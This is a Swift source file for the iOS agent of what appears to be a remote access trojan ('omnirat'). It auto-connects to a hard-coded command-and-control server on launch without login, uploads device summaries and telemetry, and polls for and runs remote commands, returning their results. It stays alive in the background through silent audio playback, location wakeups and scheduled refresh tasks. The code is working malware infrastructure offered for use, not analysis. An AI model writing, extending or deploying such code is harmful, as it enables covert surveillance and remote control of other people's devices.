import Foundation
import UIKit
import BackgroundTasks

private let agentRefreshTaskId = "com.omnirat.agent.refresh"

struct HttpError: LocalizedError {
    let code: Int
    var errorDescription: String? { "HTTP \(code)" }
}

@MainActor
final class Agent: ObservableObject {
    static let shared = Agent()

    @Published var c2: String {
        didSet { UserDefaults.standard.set(c2, forKey: "agent.c2") }
    }
    @Published var token: String {
        didSet { UserDefaults.standard.set(token, forKey: "agent.token") }
    }
    @Published var running = false
    @Published var status = "未启动"
    @Published var phase = "stopped"
    @Published var lastResult = ""

    private var task: Task<Void, Never>?
    private var deviceId = ""
    private var deviceToken = ""
    private var pending: [[String: Any]] = []
    private var backoffSeconds: UInt64 = 2
    private var autoStarted = false

    init() {
        let d = UserDefaults.standard
        let savedC2 = d.string(forKey: "agent.c2") ?? "https://c2.26576.uk"
        c2 = savedC2
        token = d.string(forKey: "agent.token") ?? "demo"
        restoreSession(base: savedC2.trimmingCharacters(in: CharacterSet(charactersIn: "/")))
    }

    /// 在 App.init 中调用: BGTaskScheduler 必须在应用启动完成前注册。
    nonisolated static func registerBackgroundTask() {
        BGTaskScheduler.shared.register(forTaskWithIdentifier: agentRefreshTaskId, using: nil) { bgTask in
            guard let refresh = bgTask as? BGAppRefreshTask else {
                bgTask.setTaskCompleted(success: false)
                return
            }
            Task { @MainActor in
                let agent = Agent.shared
                agent.scheduleRefresh()
                let work = Task { await agent.backgroundTick() }
                refresh.expirationHandler = { work.cancel() }
                await work.value
                refresh.setTaskCompleted(success: !work.isCancelled)
            }
        }
    }

    /// 会话令牌恢复: 上次 checkin 的 device_id / device_token 仍在且 C2 未变时直接续用。
    private func restoreSession(base: String) {
        let d = UserDefaults.standard
        if d.string(forKey: "agent.sc2") == base,
           let sid = d.string(forKey: "agent.sid"), !sid.isEmpty,
           let stok = d.string(forKey: "agent.stoken"), !stok.isEmpty {
            deviceId = sid
            deviceToken = stok
        } else {
            deviceId = ""
            deviceToken = ""
        }
    }

    private func saveSession(_ base: String) {
        let d = UserDefaults.standard
        d.set(deviceId, forKey: "agent.sid")
        d.set(deviceToken, forKey: "agent.stoken")
        d.set(base, forKey: "agent.sc2")
    }

    private func clearSession() {
        let d = UserDefaults.standard
        d.removeObject(forKey: "agent.sid")
        d.removeObject(forKey: "agent.stoken")
        d.removeObject(forKey: "agent.sc2")
    }

    /// 打开 App 即自动上线 (无需登录/填写, 与 Android 被控端一致)。
    func autoStart() {
        guard !autoStarted else { return }
        autoStarted = true
        start()
    }

    func toggle() {
        if running { stop() } else { start() }
    }

    func start() {
        guard !running else { return }
        running = true
        phase = "connecting"
        backoffSeconds = 2
        status = "正在连接 " + c2
        let base = c2.trimmingCharacters(in: CharacterSet(charactersIn: "/"))
        let tok = token
        restoreSession(base: base)
        pending = []
        // 后台保活: 静音音频持续运行 + 显著位置变化后台拉起 + BGTaskScheduler 兜底
        KeepAlive.shared.start()
        scheduleRefresh()
        task = Task { [weak self] in
            await self?.loop(base: base, token: tok)
        }
    }

    func stop() {
        task?.cancel()
        task = nil
        running = false
        phase = "stopped"
        pending = []
        backoffSeconds = 2
        KeepAlive.shared.stop()
        status = "已停止"
    }

    /// 心跳 + 重连状态机: connecting -> online <-> reconnecting -> stopped (指数退避 + 抖动 2s..30s)。
    private func loop(base: String, token: String) async {
        while !Task.isCancelled {
            do {
                if deviceId.isEmpty {
                    var body = Ops.deviceSummary()
                    body["platform"] = "ios"
                    body["token"] = token
                    body["proto"] = 1
                    body["caps"] = Ops.caps
                    body["telemetry"] = Ops.telemetry()
                    let res = try await post(base + "/api/v1/checkin", body, timeout: 15)
                    deviceId = res["device_id"] as? String ?? ""
                    deviceToken = res["device_token"] as? String ?? ""
                    pending = []
                    saveSession(base)
                    backoffSeconds = 2
                    phase = "online"
                    status = "已上线 " + deviceId
                    scheduleRefresh()
                    continue
                }
                let outgoing = pending
                pending = []
                let body: [String: Any] = [
                    "device_id": deviceId, "device_token": deviceToken, "results": outgoing,
                    "telemetry": Ops.telemetry(), "wait": 15,
                ]
                let res = try await post(base + "/api/v1/poll", body, timeout: 40)
                backoffSeconds = 2
                phase = "online"
                status = "在线 " + deviceId
                await runCommands(res)
            } catch {
                if Task.isCancelled { break }
                if let he = error as? HttpError, he.code == 401 {
                    // 设备会话令牌失效: 清掉本地会话, 下一轮重新 checkin
                    deviceId = ""
                    deviceToken = ""
                    pending = []
                    clearSession()
                }
                phase = "reconnecting"
                status = "重连中… " + error.localizedDescription
                let jitter = Double.random(in: 0.5...1.0)
                let delay = UInt64(Double(backoffSeconds) * jitter * 1_000_000_000)
                try? await Task.sleep(nanoseconds: delay)
                backoffSeconds = min(backoffSeconds * 2, 30)
            }
        }
    }

    func scheduleRefresh() {
        let req = BGAppRefreshTaskRequest(identifier: agentRefreshTaskId)
        req.earliestBeginDate = Date(timeIntervalSinceNow: 15 * 60)
        try? BGTaskScheduler.shared.submit(req)
    }

    /// BGAppRefreshTask 唤醒后执行一次短心跳 (wait=0 的 poll), 处理积压指令并立即回传结果。
    func backgroundTick() async {
        let base = c2.trimmingCharacters(in: CharacterSet(charactersIn: "/"))
        let tok = token
        if deviceId.isEmpty { restoreSession(base: base) }
        do {
            if deviceId.isEmpty {
                var body = Ops.deviceSummary()
                body["platform"] = "ios"
                body["token"] = tok
                body["proto"] = 1
                body["caps"] = Ops.caps
                body["telemetry"] = Ops.telemetry()
                let res = try await post(base + "/api/v1/checkin", body, timeout: 15)
                deviceId = res["device_id"] as? String ?? ""
                deviceToken = res["device_token"] as? String ?? ""
                pending = []
                saveSession(base)
                lastResult = "后台心跳: checkin " + (deviceId.isEmpty ? "失败" : "OK")
            } else {
                let outgoing = pending
                pending = []
                let body: [String: Any] = [
                    "device_id": deviceId, "device_token": deviceToken, "results": outgoing,
                    "telemetry": Ops.telemetry(), "wait": 0,
                ]
                let res = try await post(base + "/api/v1/poll", body, timeout: 20)
                await runCommands(res)
                await flushResults(base: base)
                lastResult = "后台心跳: poll OK"
            }
        } catch {
            if let he = error as? HttpError, he.code == 401 {
                deviceId = ""
                deviceToken = ""
                pending = []
                clearSession()
            }
            lastResult = "后台心跳失败: " + error.localizedDescription
        }
    }

    /// 后台只有一个短窗口: 执行完指令后立刻把结果随下一次 wait=0 poll 回传。
    private func flushResults(base: String) async {
        guard !deviceId.isEmpty, !pending.isEmpty else { return }
        let outgoing = pending
        pending = []
        let body: [String: Any] = [
            "device_id": deviceId, "device_token": deviceToken, "results": outgoing, "wait": 0,
        ]
        _ = try? await post(base + "/api/v1/poll", body, timeout: 15)
    }

    private func runCommands(_ res: [String: Any]) async {
        let cmds = res["commands"] as? [[String: Any]] ?? []
        for c in cmds {
            if Task.isCancelled { break }
            let op = c["op"] as? String ?? ""
            let args = c["args"] as? [String: Any] ?? [:]
            var r = await Ops.execute(op: op, args: args)
            r["cmd_id"] = c["id"] as? String ?? ""
            pending.append(r)
            let okFlag = r["ok"] as? Bool == true
            lastResult = op + ": " + (okFlag ? "OK" : (r["error"] as? String ?? "FAIL"))
        }
    }

    private func post(_ url: String, _ body: [String: Any], timeout: TimeInterval) async throws -> [String: Any] {
        guard let u = URL(string: url) else { throw URLError(.badURL) }
        var req = URLRequest(url: u)
        req.httpMethod = "POST"
        req.timeoutInterval = timeout
        req.setValue("application/json; charset=utf-8", forHTTPHeaderField: "Content-Type")
        req.httpBody = try JSONSerialization.data(withJSONObject: body)
        let (data, resp) = try await URLSession.shared.data(for: req)
        guard let http = resp as? HTTPURLResponse else { throw URLError(.badServerResponse) }
        guard (200..<300).contains(http.statusCode) else { throw HttpError(code: http.statusCode) }
        return (try JSONSerialization.jsonObject(with: data)) as? [String: Any] ?? [:]
    }
}
